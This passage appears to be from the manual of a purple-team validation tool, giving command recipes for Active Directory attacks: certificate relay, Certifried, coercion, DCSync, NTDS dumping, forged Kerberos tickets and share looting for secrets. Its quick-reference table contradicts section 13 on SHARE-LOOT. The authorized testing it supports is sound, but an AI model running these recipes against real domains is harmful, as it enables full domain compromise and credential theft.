- **Run:** `--target` → `ca_host`. Params: `ca_host`, `victim_dc` (default = configured DC), `listener_host` (empty = local interface routed to DC), `template` (default `DomainController`), `method` (`auto`/`petitpotam`/`printerbug`/`dfscoerce`). The listener needs an Impacket build compatible with its installed `pyOpenSSL`; the GOAD proof used an isolated Impacket 0.14 development build because Kali's 0.13.1 build failed certificate CSR creation with `pyOpenSSL` 26.4.
  ```bash
  python -m purplesploit.validation.cli run ESC8 \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <ca_host> \
    --param victim_dc=<dc_host>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={dc_tgt}` (feeds DCSync).

### ESC11 (class `adcs`, terminal `cert_issued_and_used`, mutating, **GOAD verified**)

ESC8's RPC-transport sibling: relays to the CA's RPC enrollment interface (MS-ICPR)
when request encryption is not enforced. Identical chassis otherwise.

- **Recipe:** `ntlmrelayx -t rpc://<ca_host> -rpc-mode ICPR -icpr-ca-name <ca> --adcs --template DomainController ; coerce <victim_dc> ; PKINIT with the issued pfx ; destroy key material`.
- **Prerequisites:** as ESC8, plus the CA's RPC/ICPR interface reachable without enforced request encryption. **Mutating**, `verified_recipe=True` after GOAD proof.
- **Run:** `--target` → `ca_host`. Params: `ca_host`, `victim_dc`, `listener_host`, `template`, `method`, **plus `ca`** (the issuing CA name, required for `-icpr-ca-name`).
  ```bash
  python -m purplesploit.validation.cli run ESC11 \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <ca_host> \
    --param ca=<CA_NAME> --param victim_dc=<dc_host>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={dc_tgt}`.

### CERTIFRIED (CVE-2022-26923) (class `adcs`, terminal `cert_issued_and_used`, mutating, **verified**)

Creates a computer account, sets its `dNSHostName` to the DC's (the CVE spoof),
enrolls a Machine cert as the DC, PKINITs as the DC, then deletes the computer with a
positive LDAP read-back.

- **Recipe:** `N1 CERTIFRIED (CVE-2022-26923) = certipy account create -dns <dc_fqdn> (MAQ>0) ; certipy req -template Machine -ca <ca> -target <ca_host> ; certipy auth -pfx (PKINIT as DC) ; ROLLBACK delete computer + positive LDAP read-back + destroy pfx`.
- **Prerequisites:** domain creds able to create a computer (MachineAccountQuota > 0); a susceptible AD CS CA. **Mutating** (computer created + cert issued). Rollback deletes the computer (verified bind-ok AND computer-absent) and destroys the PFX/cache. `verified_recipe=True` after a low-privilege CLI proof and `CERTIFRIED → DCSYNC` chain, both independently scored `proved`.
- **Cleanup identity:** `--cleanup-as-cred` selects a second credential from the private store for deletion and read-back only. The create, request, and PKINIT steps continue under the low-privilege identity. If that identity cannot delete the computer and no suitable cleanup selector is supplied, the rollback is unverified and chaining halts. This selector is also available to `chain` and gated `autopwn --execute`.
- **Run:** `--target` → `ca_host`. Params: `ca_host`, `ca`, `new_computer` (default `<user>_cmp_certifried`), `dc_fqdn` (the DC FQDN to spoof — operator-supplied, no default).
  ```bash
  purplesploit validate run CERTIFRIED \
    --domain <d> --dc-ip <ip> --output ./engagement \
    --as-cred <low-privilege-selector> --cleanup-as-cred <cleanup-selector> \
    --target <ca_host> --param ca=<CA_NAME> --param dc_fqdn=<dc.fqdn> \
    --yes --allow-destructive
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={dc_tgt}`.

---

## 10. Coercion & relay

### COERCION (class `coerce`, terminal `authn_success`, non-mutating, **unverified**)

Starts a capture listener and triggers a coercion (Coercer / PetitPotam / PrinterBug
/ DFSCoerce) so the victim DC authenticates to it; the captured machine-account auth
is the proof. Non-mutating, no rollback.

- **Recipe:** `#66146 C8 COERCION = start capture listener ; Coercer/PetitPotam/printerbug trigger at <victim_dc> -> <listener_host> ; captured <DC>$ auth is the proof (recipe-known, NOT lab-proven)`
- **Prerequisites:** a coercible host; a reachable listener interface. Read-only. `verified_recipe=False`.
- **Run:** `--target` → `victim_dc`. Params: `victim_dc`, `listener_host` (empty = framework-managed on the local interface), `method` (`auto`/`petitpotam`/`printerbug`/`dfscoerce`).
  ```bash
  python -m purplesploit.validation.cli run COERCION \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <victim_dc>
  ```
- **Receipt:** `authn_success` (captured auth).

### NTLM-RELAY (class `relay`, terminal `replication_dump` or `rbcd_access`, mode-dependent, **unverified**)

Runs an `ntlmrelayx` listener + coercion and relays the coerced auth. Two modes:
`smb_sam` (relay → SMB, dump SAM, **read-only**) or `ldap_rbcd` (relay → LDAP, write
RBCD, **mutating** with a verified flush rollback).

- **Recipe:** `#66146 C2 NTLM-RELAY = ntlmrelayx listener + coercion -> relay; smb_sam: -t smb:// -l <loot> -> SAM dump (replication_dump, read); ldap_rbcd: -t ldap:// --delegate-access -> RBCD write (rbcd_access, MUTATING -> verified flush rollback) (recipe-known, NOT lab-proven)`
- **Prerequisites:** a coercible host; a signing-off relay target. `smb_sam` is read-only; `ldap_rbcd` is mutating. `verified_recipe=False`.
- **Run:** `--target` → `relay_target`. Params: `relay_target`, `mode` (default `smb_sam`; choices `smb_sam`/`ldap_rbcd`), `victim_dc` (default = relay target), `listener_host`, `method`.
  ```bash
  python -m purplesploit.validation.cli run NTLM-RELAY \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <relay_target> \
    --param mode=smb_sam
  ```
- **Receipt:** `smb_sam` → `replication_dump` (SAM hashes, scrubbed); `ldap_rbcd` → `rbcd_access` with `mutation.applied=true` + verified flush rollback.

---

## 11. Replication

### DCSYNC (class `dcsync`, terminal `replication_dump`, non-mutating, verified)

DRSUAPI-replicates the krbtgt secret from a DC — the universal, non-destructive Domain
Admin proof and the reusable terminal the chain engine composes toward.

- **Recipe:** `N1 DCSYNC (b1) = impacket-secretsdump -just-dc-user krbtgt <ctx creds/hash/-k>@<dc_host> ; terminal = krbtgt replicated (read-only, no rollback; the reusable DA terminal C composes)`
- **Prerequisites:** DA-equivalent replication rights (DA creds) **or** a DC-context TGT threaded from an upstream front (`dc_tgt`). Read-only.
- **Run:** `--target` → `dc_host` (defaults to `--dc-ip`). Param: `dc_host`.
  ```bash
  python -m purplesploit.validation.cli run DCSYNC \
    --domain <d> --dc-ip <ip> --user <da_user> --password <p>
  ```
- **Chain edge:** `pre={dc_tgt, da_creds}` (either satisfies) → `eff={krbtgt, S_DA}`. This is the standard chain goal terminal.
- **Receipt:** `replication_dump`; the replicated krbtgt secret is scrubbed.

### DPAPI-BACKUP-KEY (class `dpapi`, terminal `secret_recovered`, non-mutating, verified)

Reads the domain DPAPI preferred and legacy backup keys through Impacket's LSA
RPC client. A completed proof requires a full preferred key blob; the receipt
records presence only. The key material stays in memory for opt-in reveal and
later DPAPI consumer edges.

- **Prerequisites:** DA-equivalent LSA access or a threaded DC-context ticket.
- **Run:** `--target` → `dc_host` (defaults to `--dc-ip`). Param: `dc_host`.
  ```bash
  python -m purplesploit.validation.cli run DPAPI-BACKUP-KEY \
    --domain <d> --dc-ip <ip> --user <da_user> --password <p>
  ```
- **Chain edge:** `pre={dc_tgt, da_creds}` → `eff={S_dpapi_backup_key}`. The effect
  requires a real typed secret capability, not only a declared state.
- **GOAD proof:** read-only retrieval on `dc03` confirmed both key types without
  exporting a file; the public receipt contains no key value.

### NTDS-DUMP (class `domain_dump`, terminal `replication_dump`, non-mutating, verified)

Reads the full domain credential set through Impacket's DRSUAPI `-just-dc`
mode. This is the Orange Cyberdefense `dom_admin / Dump ntds.dit` subject. A
completed proof requires a normal tool exit, a complete `krbtgt` account
record, and at least one other distinct account record. Account hashes and
Kerberos keys remain in memory as typed credentials for later chain edges;
the public receipt records only the account count.

- **Prerequisites:** DA-equivalent replication rights or a threaded DC-context ticket.
- **Run:** `--target` → `dc_host` (defaults to `--dc-ip`). Param: `dc_host`.
  ```bash
  python -m purplesploit.validation.cli run NTDS-DUMP \
    --domain <d> --dc-ip <ip> --user <da_user> --password <p>
  ```
- **Chain edge:** `pre={dc_tgt, da_creds}` → `eff={S_domain_hashes, krbtgt}`.
  The full-domain state requires a completed, typed capability. Recovered
  account credentials can be selected by principal for downstream edges.

---

## 12. Kerberos ticket forging (T4)

All four forge a ticket **offline** and re-authenticate with it (`nxc --use-kcache`);
the forged-ticket login is the terminal. Non-mutating (no AD change). The **signing
key is a secret**: for standalone dispatch supply it via a file so it never appears
in argv / a preview:

```
--forge-key-file <file>       # the hex krbtgt or service key
--forge-key-kind {aes,nt}     # how to pass it to ticketer (default aes)
--forge-key-nt-file <file>    # the krbtgt NT hash (Sapphire needs both AES + NT)
```

In a chain, the signing key is threaded from an upstream KRBTGT-producing edge (e.g.
DCSYNC) rather than a file: `forge_common.signing_key(ctx)` reads
`ctx.input_caps["aes_key"]` (kind `aes`) or `ctx.input_caps["nt_hash"]` (kind `nt`) first,
and falls back to `config.forge_key` (`--forge-key-file`) only for a standalone run. If
neither is present it returns `(None, None)` and the edge **fails closed** — an operator
key is never substituted for an absent or invalid threaded key.

### GOLDEN-TICKET (class `kerberos_forge`, terminal `authn_success`, non-mutating, verified)

Forges a TGT with the krbtgt key impersonating any principal.

- **Recipe:** `T4 GOLDEN = impacket-ticketer -aesKey/-nthash <krbtgt> -domain-sid <SID> -domain <d> -user-id 500 -groups 512 <user> ; nxc --use-kcache reauth (terminal = forged-ccache login Pwn3d)`
- **Prerequisites:** the **krbtgt key** (`--forge-key-file`). Non-mutating.
- **Run:** `--target` → `reauth_target`. Params: `forged_user` (default `Administrator`), `groups` (default `512` = Domain Admins), `user_id` (default `500`), `domain_sid` (auto-resolved if omitted), `reauth_target`.
  ```bash
  python -m purplesploit.validation.cli run GOLDEN-TICKET \
    --domain <d> --dc-ip <ip> --target <reauth_host> \
    --forge-key-file ./krbtgt.aes.key --forge-key-kind aes
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_persistence}`.

### SILVER-TICKET (class `kerberos_forge`, terminal `authn_success`, non-mutating, verified)

Forges a service ticket with a **service account's key** (service-scoped, not
domain-wide).

- **Recipe:** `T4 SILVER = impacket-ticketer -nthash/-aesKey <service_key> -domain-sid <SID> -domain <d> -spn cifs/<host> -user-id 500 <user> ; nxc --use-kcache reauth (service-scoped; recipe pinned in-lab)`
- **Prerequisites:** the **service account's key** (`--forge-key-file`). Non-mutating.
- **Run:** `--target` → `service_host`. Params: `service_host`, `forged_user` (default `Administrator`), `user_id` (default `500`), `domain_sid`.
  ```bash
  python -m purplesploit.validation.cli run SILVER-TICKET \
    --domain <d> --dc-ip <ip> --target <service_host> \
    --forge-key-file ./svc.key --forge-key-kind nt
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_computer_control}`.

### DIAMOND-TICKET (class `kerberos_forge`, terminal `authn_success`, non-mutating, verified)

Requests a real TGT then re-signs it with the krbtgt key (`-request`), editing the PAC
— stealthier than Golden.

- **Recipe:** `T4 DIAMOND = impacket-ticketer -request -user <lowpriv> -password/-hashes -aesKey/-nthash <krbtgt> -domain-sid <SID> -domain <d> -groups 512 <user> ; nxc --use-kcache reauth (recipe pinned in-lab)`
- **Prerequisites:** the **krbtgt key** (`--forge-key-file`) **and** valid low-priv creds (`--user` + password/hash for the `-request` leg). Non-mutating.
- **Run:** `--target` → `reauth_target`. Params: `forged_user` (default `diamond_pwn`), `groups` (default `512`), `user_id` (default `500`), `domain_sid`, `reauth_target`.
  ```bash
  python -m purplesploit.validation.cli run DIAMOND-TICKET \
    --domain <d> --dc-ip <ip> --user <lowpriv> --password <p> --target <reauth_host> \
    --forge-key-file ./krbtgt.aes.key
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_persistence}`.

### SAPPHIRE-TICKET (class `kerberos_forge`, terminal `authn_success`, non-mutating, verified)

Like Diamond but injects a high-privilege principal's **real PAC** via S4U2self+U2U —
needs both the krbtgt AES key and NT hash.

- **Recipe:** `T4 SAPPHIRE = impacket-ticketer -request -impersonate <DA> -user <lowpriv> -password/-hashes -aesKey <krbtgt_aes> -nthash <krbtgt_nt> -domain-sid <SID> -domain <d> <user> ; nxc --use-kcache reauth (recipe pinned in-lab)`
- **Prerequisites:** the **krbtgt AES key** (`--forge-key-file`, kind `aes`) **and** the **krbtgt NT hash** (`--forge-key-nt-file`), plus low-priv creds for `-request`. Non-mutating.
- **Run:** `--target` → `reauth_target`. Params: `impersonate` (default `Administrator`), `forged_user` (default `sapphire_pwn`), `domain_sid`, `reauth_target`.
  ```bash
  python -m purplesploit.validation.cli run SAPPHIRE-TICKET \
    --domain <d> --dc-ip <ip> --user <lowpriv> --password <p> --target <reauth_host> \
    --forge-key-file ./krbtgt.aes.key --forge-key-nt-file ./krbtgt.nt.hash
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_persistence}`.

---

## 13. Share discovery & loot

### OPENSHARES-WRITE (class `openshares`, terminal `file_write_readback`, mutating, verified)

Writes a uniquely-named canary file to a writable SMB share, reads it back and
compares its SHA-256, then deletes it and verifies the deletion — proving the share
is writable without leaving an artifact.

- **Recipe:** `#66146 OPENSHARES-WRITE = smbclient //<host>/<share> put canary ; get + sha256 compare ; ROLLBACK rm + readback-absent verify (PROVED srv02/srv03 all+public)`
- **Prerequisites:** domain creds with write to the target share. **Mutating** — writes then deletes a canary; rollback verified by read-back-absent.
- **Run:** `--target` → `share`. Params: `share`, `canary_name` (default a random `vrcheck_<hex>.txt`; must be a bare file name).
  ```bash
  python -m purplesploit.validation.cli run OPENSHARES-WRITE \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <share>
  ```
- **Receipt:** `file_write_readback`; `mutation.rollback.verified=true`.

### SHARE-LOOT (class `share_loot`, terminal `share_inventory`, non-mutating, read-only, verified for bounded SMB/NFS reads)

The first joint **Windows/Linux** module. Discovers SMB **or** NFS shares across a
host scope, crawls them **read-only** with hard bounds, builds an inventory under
**opaque location IDs**, searches fetched files for secrets with a curated rule pack,
and (on a GPP `cpassword` hit) decrypts a usable credential. **Detection-only and
secret-safe by construction** — recovered values never enter the receipt.

- **Recipe:** `SHARE-LOOT = SMB (impacket listShares+listPath) or NFS (pyNfsClient multi-method export discovery + readdirplus) -- read-only, bounded, opaque IDs + loot search + GPP-cpassword creds`
- **Read-only by construction:** the SMB reader uses only impacket list/read ops; the
  NFS reader uses only `Mount.export`/`mnt` + `NFSv3.readdirplus`/`lookup`/`read`.
  No write/create/remove verb is ever built. A unit test asserts this.

**Transport (`config.share_protocol`):**

- **`smb` (default):** discovery via a single programmatic `SMBConnection.listShares()`
  per host (read-only — no `smbclient -L` shell, no write-probe); crawl via recursive
  `listPath` / bounded `getFile`.
- **`nfs` (NFSv3):** discovery **unions four independent methods** so a single wrong
  source cannot hide an export — (1) programmatic `Mount.export()`, (2) `showmount -e`,
  (3) `nmap --script nfs-showmount`, (4) `rpcinfo` liveness. Every CLI method runs as
  an argv **list** through the injected runner (no shell string); a missing tool
  degrades that one method to `ran=False` and never aborts. The receipt records each
  method's `ran` / `found` / `new`. This satisfies the "don't rely only on showmount"
  directive. Export **paths** are the NFS access-control catalog (the analogue of SMB
  share names) and surface in the receipt under the safe-name policy; file/dir paths
  beneath an export stay opaque.
  Install the optional Python client with `pip install '.[nfs]'` from `python/`.
  Its RPC transport binds a reserved source port (500–1023); run with permission
  to bind that range. Without that permission the reader fails immediately with
  `nfs_reserved_rpc_port_unavailable` instead of retrying indefinitely.

**Access mode (`config.share_access_mode`):**

- **`crawl` (default):** programmatic client reads without an OS mount. SMB needs no
  mount privilege; the NFS client needs permission to bind a reserved RPC source port.
- **`mount` (S1b):** the kernel SMB/NFS client mounts each discovered share **read-only**
  (`ro,nosuid,nodev,noexec`) and the mounted, attacker-controlled tree is crawled with a
  **descriptor-anchored containment walk** (`mount_reader._ContainedDir`): `mnt_id`-pinned
  `openat` traversal (`O_NOFOLLOW` dir fds; `O_PATH` file pins reopened via `/proc/self/fd`)
  so a symlink / `..` / cross-mount inside the share can never escape the mount root; symlink
  and non-regular entries are skipped. Needs `CAP_SYS_ADMIN`; SMB creds go in a `0600` file
  (never argv); a mount failure is a per-share `denied`; if **nothing** can be mounted the
  terminal is `inconclusive:mount_unavailable` (never a false success); teardown always
  unmounts. Use `mount` when the programmatic client can't speak the dialect (SMB3
  encryption, Kerberos-auth mounts, NFSv4, DFS); otherwise `crawl` is the safer default.

**Bounds (all `config`, enforced during traversal; a bound hit → an explicit
`partial` outcome, never silent truncation):** `share_max_shares` (64),
`share_max_depth` (12), `share_max_entries` (50000), `share_max_files` (20000),
`share_crawl_deadline_s` (300, a whole-run wall-clock deadline). Plus cycle/visited
detection.

**Loot search (`config.loot_enabled`, default on):** filename rules
(`id_rsa`/`.ppk`/`.kdbx`/`.pfx`/`unattend.xml`/`web.config`/`.env`/`Groups.xml`/…)
mark fetch-worthy files; content rules (PRIVATE KEY blocks, GPP `cpassword`, AWS keys,
DB connection strings, API/Slack tokens, password assignments) scan the fetched bytes.
Fetch is bounded by `loot_max_fetch_files` (2000), `loot_max_file_bytes` (2 MB),
`loot_max_fetch_bytes_total` (200 MB); binaries skipped; deadline-gated.

**Receipt (`share_inventory`):** `ok=true` when ≥1 readable share/export was crawled.
Carries per-host/per-share outcomes (`listed-ok` / `denied` / `unreachable` /
`malformed` / `truncated` / `not_crawled`), a `coverage` block, the multi-method
`discovery` log, a loot summary (presence **counts** by category + opaque `loc:` hit
IDs), and a `usable_credentials` **presence count only**. `complete` means the edge
*observed access* (so a bounded crawl still yields loot); exhaustive coverage is a
separate dimension (`coverage.complete` + `partial:*` errors).

**Secret handling:** raw host/share/path → opaque `loc:<rand>` map lives **only** in
the operator out-of-band store (`loot_store_dir`, default `<output>/loot-store`,
mode `0600`), never the receipt. Recovered secret values / GPP-decrypted credentials
go to that store and to an in-memory `Capability` — never the receipt. A path is never
a proof-token input.

**Chain edge:** `pre={S0_user_creds}` → `eff={S_looted_creds}`. On a usable-credential
hit, `produced()` emits an in-memory `Capability(S_looted_creds, CAP_PASSWORD, value,
principal)` the engine can thread to a downstream edge (looted cred → pivot). The
credential value is never serialized.

**Run (CLI).** `--target` is the host scope; several hosts go in `--param hosts=h1,h2,h3`
(comma-separated). The SHARE-LOOT knobs are flags; omit them for the defaults.

```bash
# SMB crawl (default)
python -m purplesploit.validation.cli run SHARE-LOOT \
  --domain <d> --dc-ip <ip> --target <host> --user <u> --password <p>

# Reuse a retained CIFS service ticket from a previous technique
python -m purplesploit.validation.cli creds list --output <engagement-dir>
python -m purplesploit.validation.cli run SHARE-LOOT \
  --domain <d> --dc-ip <ip> --dns-server <resolver> --target <ticket-host> \
  --as-cred <store-index> --output <engagement-dir> --yes

# NFS, several hosts, tuned bounds
python -m purplesploit.validation.cli run SHARE-LOOT \
  --domain <d> --dc-ip <ip> --param hosts=10.0.0.5,10.0.0.6 \
  --share-protocol nfs --share-max-depth 6 --share-crawl-deadline 120

# kernel read-only mount + contained crawl (needs CAP_SYS_ADMIN)
python -m purplesploit.validation.cli run SHARE-LOOT \
  --domain <d> --dc-ip <ip> --target <host> --user <u> --password <p> \
  --share-access-mode mount
```

Flags: `--share-protocol {smb,nfs}`, `--share-access-mode {crawl,mount}`, `--loot-store-dir`,
`--no-loot`, `--share-max-shares`, `--share-max-depth`, `--share-max-entries`,
`--share-max-files`, `--share-crawl-deadline` (seconds). SHARE-LOOT is **not** mapped from
aranum findings, so the `pipeline` mode never dispatches it — it is `run`-driven (or chained
as a `pre={S0_user_creds}` edge).

Stored service tickets expose their service class and host in credential-list
metadata. A CIFS ticket can run the SMB reader on its issuing host; a ticket
for another service, a different host, or NFS is rejected. Automatic hopping
scans only that host under the ticket and does not run domain graph collection.
The [live GenericAll/RBCD handoff](../reviews/IOC25-GENERICALL-SERVICE-TICKET-SHARE-LIVE-30NOV2026.md)
shows the separate CLI commands and independent share score.

Python-API invocation (equivalent; used by the live proofs):

```python
from pathlib import Path
from purplesploit.validation.config import ValidationConfig
from purplesploit.validation.executors import get_executor
from purplesploit.validation.executors.base import (
    ExecutorContext, SubprocessRunner, AuthorizedLabProvider)
from purplesploit.validation.findings import NormalizedFinding

cfg = ValidationConfig(
    domain="north.sevenkingdoms.local", dc_ip="10.0.0.10",
    username="vagrant", password="vagrant",
    share_protocol="nfs",          # or "smb"
    output_dir=Path("./validation-run"),
)
ctx = ExecutorContext(
    config=cfg, runner=SubprocessRunner(cfg.tool_timeout_s),
    authorizer=AuthorizedLabProvider(cfg.authorized),
    output_dir=cfg.output_dir / "receipts",
)
edge = get_executor("SHARE-LOOT")
finding = NormalizedFinding(
    source={}, finding_id="operator-SHARE-LOOT", host="10.0.0.10",
    technique="SHARE-LOOT", technique_class="share_loot",
    entity={"hosts": "10.0.0.10"})
receipt = edge.run(ctx, finding)
```

> **Note.** The `pipeline` mode does not dispatch SHARE-LOOT (no aranum findings mapper
> entry) — it is reached through `run` (above) or as a chain edge. The Python-API fields
> are the real `ValidationConfig` / `ExecutorContext` / `NormalizedFinding` members.

---

## 14. Quick reference

| Technique | Class | Terminal | Mutating | Destructive | Verified | `run --target` → | Chain edge (`pre` → `eff`) |
|-----------|-------|----------|:---:|:---:|:---:|------|------|
| KERBEROAST | kerberoast | authn_success | – | – | yes | `principal` | run/pipeline only |
| ASREP | asrep | authn_success | – | – | yes | `principal` | run/pipeline only |
| TARGETED-KERBEROAST | acl | authn_success | yes | – | yes | `victim` | S0_user_creds → S_acl_cred |
| RBCD | delegation | rbcd_access | yes | – | yes | `delegate_to` | run/pipeline only |
| CONSTRAINED-DELEG-PT | delegation | authn_success | – | – | yes | `target_host` | run/pipeline only |
| UNCONSTRAINED-DELEG | delegation | replication_dump | – | – | **no** | `victim_dc` | run/pipeline only |
| LAPS | laps | authn_success | – | – | **no** | `target_host` | run/pipeline only |
| GMSA-READ | credential_access | secret_recovered | – | – | yes | `dc_host` | S0_user_creds → S_looted_creds |
| SAM-DUMP | credential_access | secret_recovered | – | – | yes | `target_host` | S0_user_creds → S_looted_creds + S_nt_hash_creds |
| LSA-DUMP | credential_access | secret_recovered | – | – | yes | `target_host` | S0_user_creds → S_looted_creds + S_nt_hash_creds |
| PASS-THE-HASH | lateral_movement | authn_success | – | – | yes | `target_host` | S_nt_hash_creds → local_admin:host |
| SHADOW-CREDS | shadow_creds | secret_recovered | yes | – | yes | `account` | run/pipeline only |
| WRITE-DACL | acl | file_write_readback | yes | – | yes | `target` | S0_user_creds → S_acl_control |
| WRITE-OWNER | acl | file_write_readback | yes | – | yes | `target` | S0_user_creds → S_acl_control |
| ADD-MEMBER | acl | file_write_readback | yes | – | yes | `group` | S0_user_creds → S_acl_control |
| FORCE-CHANGE-PASSWORD | acl | authn_success | yes | **yes** | yes | `victim` | S0_user_creds → S_acl_cred |
| GENERIC-ALL | acl | (pivot) | yes | **yes** | yes | `target` | {S0_user_creds,S_acl_control} → {S_acl_cred,S_impersonation_tgt} |
| GPO-ABUSE | acl | file_write_readback | yes | **yes** | **no** | `gpo_guid` | S0_user_creds → S_acl_control |
| ADCS-ESC1 | adcs | cert_issued_and_used | yes | – | yes | `ca_host` | run/pipeline only |
| ESC8 | adcs | cert_issued_and_used | yes | – | yes | `ca_host` | S0_user_creds → dc_tgt |
| ESC11 | adcs | cert_issued_and_used | yes | – | yes | `ca_host` | S0_user_creds → dc_tgt |
| CERTIFRIED | adcs | cert_issued_and_used | yes | – | yes | `ca_host` | S0_user_creds → dc_tgt |
| COERCION | coerce | authn_success | – | – | **no** | `victim_dc` | run/pipeline only |
| NTLM-RELAY | relay | replication_dump / rbcd_access | mode | – | **no** | `relay_target` | run/pipeline only |
| DCSYNC | dcsync | replication_dump | – | – | yes | `dc_host` | {dc_tgt, da_creds} → {krbtgt, S_DA} |
| GOLDEN-TICKET | kerberos_forge | authn_success | – | – | yes | `reauth_target` | S0_user_creds → S_persistence |
| SILVER-TICKET | kerberos_forge | authn_success | – | – | yes | `service_host` | S0_user_creds → S_computer_control |
| DIAMOND-TICKET | kerberos_forge | authn_success | – | – | yes | `reauth_target` | S0_user_creds → S_persistence |
| SAPPHIRE-TICKET | kerberos_forge | authn_success | – | – | yes | `reauth_target` | S0_user_creds → S_persistence |
| OPENSHARES-WRITE | openshares | file_write_readback | yes | – | yes | `share` | run/pipeline only |
| SHARE-LOOT | share_loot | share_inventory | – | – | **no** | Python API only (see §13) | S0_user_creds → S_looted_creds |

**Verified = no** means recipe-known but not lab-proven: the technique ships honest,
with unverified tool-output markers, and reports not-proved / inconclusive rather than
inventing a result. **Run/pipeline only** edges lack capability-state metadata and do
not participate in a composed `chain`.
